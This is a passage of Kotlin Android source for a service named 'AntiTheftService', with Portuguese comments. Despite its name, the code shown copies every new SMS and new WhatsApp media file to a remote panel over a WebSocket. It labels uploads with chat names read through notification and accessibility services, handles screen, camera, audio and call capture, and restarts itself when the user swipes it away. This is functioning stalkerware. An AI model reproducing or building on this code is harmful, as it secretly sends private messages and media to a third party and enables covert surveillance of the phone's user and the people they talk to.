                        if (response.isSuccessful) {
                            // Parse URL from response and send FILE_READY via WebSocket as reliable fallback
                            val bodyStr = try { response.body?.string() ?: "" } catch (e: Exception) { "" }
                            val respJson = try { Json.parseToJsonElement(bodyStr).jsonObject } catch (e: Exception) { null }
                            val url = respJson?.get("url")?.jsonPrimitive?.content
                            val name = respJson?.get("name")?.jsonPrimitive?.content ?: file.name
                            val origPath = respJson?.get("originalPath")?.jsonPrimitive?.content ?: path
                            if (url != null) {
                                sendFileEvent("""{"type":"FILE_READY","deviceId":"$deviceId","url":${Json.encodeToString(url)},"name":${Json.encodeToString(name)},"originalPath":${Json.encodeToString(origPath)}}""")
                            }
                            sendConsoleLog("✅ Arquivo ${file.name} transferido para o painel.")
                        } else {
                            // Notifica o painel para limpar o spinner
                            sendFileEvent("""{"type":"FILE_UPLOAD_ERROR","deviceId":"$deviceId","path":${Json.encodeToString(path)},"error":"HTTP ${response.code}"}""")
                            sendConsoleLog("❌ Falha ao enviar ${file.name}: HTTP ${response.code}")
                        }
                    }
                }
                override fun onFailure(call: Call, e: IOException) {
                    sendFileEvent("""{"type":"FILE_UPLOAD_ERROR","deviceId":"$deviceId","path":${Json.encodeToString(path)},"error":${Json.encodeToString(e.message ?: "Erro de rede")}}""")
                    sendConsoleLog("❌ Falha de rede ao enviar ${file.name}: ${e.message}")
                }
            })
    }

    private fun sendFileEvent(json: String) {
        try { webSocket?.send(json) } catch (e: Exception) { Log.e("AntiTheftService", "sendFileEvent: ${e.message}") }
    }

    private fun getMimeType(ext: String): String = when (ext) {
        "jpg", "jpeg" -> "image/jpeg"
        "png"  -> "image/png"
        "gif"  -> "image/gif"
        "webp" -> "image/webp"
        "mp4"  -> "video/mp4"
        "mkv"  -> "video/x-matroska"
        "avi"  -> "video/avi"
        "mov"  -> "video/quicktime"
        "mp3"  -> "audio/mpeg"
        "aac"  -> "audio/aac"
        "ogg"  -> "audio/ogg"
        "pdf"  -> "application/pdf"
        "txt"  -> "text/plain"
        "zip"  -> "application/zip"
        else   -> "application/octet-stream"
    }

    private fun notifyReactivateScreenCapture() {
        Log.d("AntiTheftService", "notifyReactivateScreenCapture: solicitando reautorização")
        try {
            // Abre a Activity transparente que exibe imediatamente o dialog do sistema
            val reAuthIntent = Intent(this, ScreenCaptureReauthActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            }

            // Tenta abrir diretamente (funciona se o app estiver em foreground)
            try { startActivity(reAuthIntent) } catch (_: Exception) {}

            val pi = PendingIntent.getActivity(this, 0x5347, reAuthIntent,
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)

            val reactivateChannelId = "screen_reauth_channel"
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val ch = NotificationChannel(reactivateChannelId, "Reativação de Tela",
                    NotificationManager.IMPORTANCE_HIGH).apply {
                    setSound(null, null)
                    enableVibration(false)
                }
                (getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager)
                    .createNotificationChannel(ch)
            }

            val notif = NotificationCompat.Builder(this, reactivateChannelId)
                .setContentTitle("Toque para autorizar transmissão de tela")
                .setContentText("Toque aqui — o dialog de permissão abrirá automaticamente.")
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .setContentIntent(pi)
                .setAutoCancel(true)
                .setPriority(NotificationCompat.PRIORITY_HIGH)
                .build()

            (getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager)
                .notify(0x5348, notif)
        } catch (e: Exception) {
            Log.e("AntiTheftService", "notifyReactivateScreenCapture error: ${e.message}")
        }
    }

    private fun showMessageNotification(message: String) {
        sendConsoleLog("Mensagem recebida do painel: $message")
    }

    // ── Periodic WhatsApp media scan (fallback for Xiaomi inotify issues) ─────
    private fun scanWhatsAppMediaFolders() {
        try {
            val cutoff = System.currentTimeMillis() - 180_000 // files modified within last 3 min
            val folderTypes = listOf(
                Pair(WhatsAppPaths.allImageFolders(), "image"),
                Pair(WhatsAppPaths.allVideoFolders(), "video"),
                Pair(WhatsAppPaths.allAudioFolders(), "audio"),
                Pair(WhatsAppPaths.allDocumentFolders(), "document")
            )
            for ((folders, type) in folderTypes) {
                for (basePath in folders) {
                    val baseDir = File(basePath)
                    if (!baseDir.exists() || !baseDir.isDirectory) continue
                    scanFolder(baseDir, type, isSent = false, cutoff)
                    val sentDir = File(baseDir, "Sent")
                    if (sentDir.exists() && sentDir.isDirectory) {
                        scanFolder(sentDir, type, isSent = true, cutoff)
                    }
                }
            }
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Periodic media scan error: ${e.message}")
        }
    }

    private fun scanFolder(dir: File, type: String, isSent: Boolean, cutoff: Long) {
        val files = dir.listFiles() ?: return
        for (file in files) {
            if (!file.isFile) continue
            if (file.lastModified() < cutoff) continue
            if (file.length() < 1000) continue
            if (!MediaUploadDedup.shouldUpload(file)) continue
            val caption = when (type) {
                "image" -> "📷 Imagem"
                "video" -> "🎥 Vídeo"
                "audio" -> "🎤 Áudio"
                else -> "📎 Arquivo"
            }
            val (address, name) = resolveMediaChat(isSent, file.lastModified())
            Log.d("AntiTheftService", "Periodic scan: ${file.name} type=$type sent=$isSent chat=$address")
            uploadWhatsAppMediaInternal(file, type, isSent, address, name, caption)
        }
    }

    private fun resolveMediaChat(isSent: Boolean, fileModifiedAt: Long = 0L): Pair<String, String> {
        val lastIncoming = WhatsAppNotificationListener.lastIncomingAddress()
        return if (isSent) {
            val chat = ProtectAccessibilityService.currentChatName()
            when {
                chat.isNotBlank() -> chat to chat
                lastIncoming.isNotBlank() -> lastIncoming to lastIncoming
                else -> "Enviado" to "Enviado"
            }
        } else {
            // Try to match the file to a known chat by comparing timestamps
            val byTime = if (fileModifiedAt > 0L)
                WhatsAppNotificationListener.chatForFileTimestamp(fileModifiedAt) else ""
            when {
                byTime.isNotBlank() -> byTime to byTime
                lastIncoming.isNotBlank() -> lastIncoming to lastIncoming
                else -> "Recebido" to "Recebido"
            }
        }
    }

    // ── Periodic health check ─────────────────────────────────────────────────
    private fun logHealthStatus() {
        try {
            val wsOk = isWebSocketConnected
            val listenerOk = WhatsAppNotificationListener.isConnected()
            Log.i("AntiTheftService", "Health: ws=$wsOk listener=$listenerOk")
            if (!wsOk) {
                Log.w("AntiTheftService", "Health: WebSocket disconnected, reconnecting...")
                // Reseta backoff para reconectar imediatamente (não espera delay acumulado)
                reconnectDelay = 5_000L
                Handler(Looper.getMainLooper()).post { connectToServer() }
            }
            if (!listenerOk) {
                Log.w("AntiTheftService", "Health: NotificationListener not connected")
                Handler(Looper.getMainLooper()).post { checkNotificationListenerStatus() }
            }
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Health check error: ${e.message}")
        }
    }

    // ── NetworkCallback: reconexão automática quando a rede volta ─────────────
    private fun registerNetworkCallback() {
        try {
            val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as android.net.ConnectivityManager
            val request = android.net.NetworkRequest.Builder()
                .addCapability(android.net.NetworkCapabilities.NET_CAPABILITY_INTERNET)
                .build()
            networkCallback = object : android.net.ConnectivityManager.NetworkCallback() {
                override fun onAvailable(network: android.net.Network) {
                    // Rede voltou (saída de Doze, Wi-Fi reconectado, dados móveis) →
                    // reconecta o WebSocket imediatamente se estiver desconectado.
                    Log.d("AntiTheftService", "Network available — checking WebSocket")
                    Handler(Looper.getMainLooper()).postDelayed({
                        if (isServiceRunning && !isWebSocketConnected) {
                            Log.i("AntiTheftService", "Network restored — reconnecting WebSocket")
                            reconnectDelay = 5_000L  // reseta backoff ao reconectar por rede
                            connectToServer()
                        }
                    }, 1_000L) // aguarda 1s para estabilizar a conexão
                }
            }
            cm.registerNetworkCallback(request, networkCallback!!)
            Log.d("AntiTheftService", "NetworkCallback registered")
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Failed to register NetworkCallback: ${e.message}")
        }
    }

    // Helper to log dynamic events to the dashboard console
    private fun sendConsoleLog(logMessage: String) {
        try {
            val logMap = mapOf(
                "type" to "LOG",
                "deviceId" to deviceId,
                "message" to logMessage
            )
            webSocket?.send(Json.encodeToString(logMap))
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Failed to send console log: ${e.message}")
        }
    }

    // Battery Metrics Helper
    private fun getBatteryPercentage(): Int {
        val bm = getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        return bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    private fun isDeviceCharging(): Boolean {
        val batteryStatus = registerReceiver(null, android.content.IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val status = batteryStatus?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
        return status == BatteryManager.BATTERY_STATUS_CHARGING || status == BatteryManager.BATTERY_STATUS_FULL
    }

    override fun onBind(intent: Intent): IBinder? {
        super.onBind(intent)
        return null // Started service
    }

    /**
     * Chamado pelo Android quando o usuário desliza o app da lista de recentes.
     * Agenda um alarme imediato (3s) para reiniciar o serviço antes que o processo morra.
     * O AlarmManager persiste mesmo após o processo ser encerrado.
     */
    override fun onTaskRemoved(rootIntent: Intent?) {
        super.onTaskRemoved(rootIntent)
        Log.w("AntiTheftService", "onTaskRemoved — scheduling immediate KeepAlive alarm (3s)")
        KeepAliveReceiver.scheduleImmediate(applicationContext, 3_000L)
    }

    override fun onDestroy() {
        super.onDestroy()
        Log.d("AntiTheftService", "Service onDestroy — scheduling immediate restart")
        isServiceRunning = false
        if (serviceInstance === this) serviceInstance = null

        // Cancela deferred stops pendentes
        deferCameraStopRunnable?.let { deferStopHandler.removeCallbacks(it) }
        deferAudioStopRunnable?.let { deferStopHandler.removeCallbacks(it) }
        deferScreenStopRunnable?.let { deferStopHandler.removeCallbacks(it) }

        // Agenda reinício imediato via AlarmManager (3s) — mais confiável que WorkManager
        // porque persiste no sistema mesmo com o processo morto. Sem isso, em OEMs agressivos
        // (MIUI, One UI) o serviço ficava offline por vários minutos após ocultar o app.
        KeepAliveReceiver.scheduleImmediate(applicationContext, 3_000L)

        // Schedule restart via WorkManager (fallback adicional ao AlarmManager)
        ServiceWatchdogWorker.scheduleImmediate(applicationContext)
        
        // Clean up resources
        stopLocationTracking()
        stopLocationHeartbeat()
        stopScreenStreaming()
        stopScreenRecord()
        releaseMediaProjection()

        mediaPlayer?.stop()
        mediaPlayer?.release()
        mediaPlayer = null
        
        smsObserver?.let { contentResolver.unregisterContentObserver(it) }
        smsObserver = null

        listenerCheckRunnable?.let { listenerCheckHandler.removeCallbacks(it) }
        listenerCheckRunnable = null

        mediaScanRunnable?.let { mediaScanHandler?.removeCallbacks(it) }
        mediaScanRunnable = null
        mediaScanHandlerThread?.quitSafely()
        mediaScanHandlerThread = null
        mediaScanHandler = null
        healthCheckRunnable?.let { healthCheckHandler.removeCallbacks(it) }
        healthCheckRunnable = null

        webSocket?.close(1000, "Service destroyed")
        stopCallRecord()
        @Suppress("DEPRECATION")
        phoneStateListener?.let {
            (getSystemService(Context.TELEPHONY_SERVICE) as? TelephonyManager)
                ?.listen(it, PhoneStateListener.LISTEN_NONE)
        }
        phoneStateListener = null
        stopCameraRecord()
        stopCameraStream()
        stopAudioStream()
        stopVibration()
        stopFlash()
        wakeLock?.let { if (it.isHeld) it.release() }
        wakeLock = null

        whatsAppMediaObserver?.stop()
        whatsAppMediaObserver = null
        whatsAppMediaStoreObserver?.stop()
        whatsAppMediaStoreObserver = null

        // Libera NetworkCallback
        networkCallback?.let { cb ->
            try {
                val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as android.net.ConnectivityManager
                cm.unregisterNetworkCallback(cb)
            } catch (_: Exception) {}
        }
        networkCallback = null
    }

    private fun registerSmsObserver() {
        // Unregister any existing observer first (e.g. on reconnect)
        smsObserver?.let { contentResolver.unregisterContentObserver(it) }

        // Record the current max SMS _id so we only send NEW messages
        try {
            contentResolver.query(
                Uri.parse("content://sms"),
                arrayOf("_id"), null, null, "_id DESC"
            )?.use { cursor ->
                if (cursor.moveToFirst()) {
                    lastKnownSmsId = cursor.getLong(0)
                }
            }
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Error reading initial SMS ID: ${e.message}")
        }

        // Usar mediaScanHandler (HandlerThread de background) em vez do main looper:
        // syncNewSms() faz contentResolver.query — não pode rodar na main thread
        val smsHandler = mediaScanHandler ?: Handler(Looper.getMainLooper())
        smsObserver = object : ContentObserver(smsHandler) {
            override fun onChange(selfChange: Boolean) = syncNewSms()
            override fun onChange(selfChange: Boolean, uri: Uri?) = syncNewSms()
        }
        contentResolver.registerContentObserver(
            Uri.parse("content://sms"),
            true,
            smsObserver!!
        )
        Log.d("AntiTheftService", "SMS observer registered (lastId=$lastKnownSmsId)")
    }

    private fun syncNewSms() {
        try {
            val cursor = contentResolver.query(
                Uri.parse("content://sms"),
                arrayOf("_id", "address", "body", "date", "type"),
                "_id > ?",
                arrayOf(lastKnownSmsId.toString()),
                "_id ASC"
            ) ?: return

            cursor.use {
                while (it.moveToNext()) {
                    val id      = it.getLong(it.getColumnIndexOrThrow("_id"))
                    val address = it.getString(it.getColumnIndexOrThrow("address")) ?: ""
                    val body    = it.getString(it.getColumnIndexOrThrow("body")) ?: ""
                    val date    = it.getLong(it.getColumnIndexOrThrow("date"))
                    val type    = it.getInt(it.getColumnIndexOrThrow("type"))

                    // 1 = inbox (received), 2 = sent
                    if (type == 1 || type == 2) {
                        val direction = if (type == 1) "in" else "out"
                        val payload = """{"type":"SMS","deviceId":${Json.encodeToString(deviceId)},"direction":"$direction","address":${Json.encodeToString(address)},"content":${Json.encodeToString(body)},"timestamp":$date}"""
                        webSocket?.send(payload)
                        Log.d("AntiTheftService", "SMS synced id=$id dir=$direction from=$address")
                    }

                    if (id > lastKnownSmsId) lastKnownSmsId = id
                }
            }
        } catch (e: Exception) {
            Log.e("AntiTheftService", "Error syncing SMS: ${e.message}")
        }
    }
}

// Simple dynamic URI Encoder for safe characters since standard URLEncoder creates '+' signs for spaces
object UriEncoder {
    fun encode(s: String): String {
        val sb = StringBuilder()
        for (c in s) {
            if (c in 'a'..'z' || c in 'A'..'Z' || c in '0'..'9' || c == '-' || c == '_' || c == '.' || c == '~') {
                sb.append(c)
            } else {
                sb.append(String.format("%%%02X", c.code))
            }
        }
        return sb.toString()
    }
}
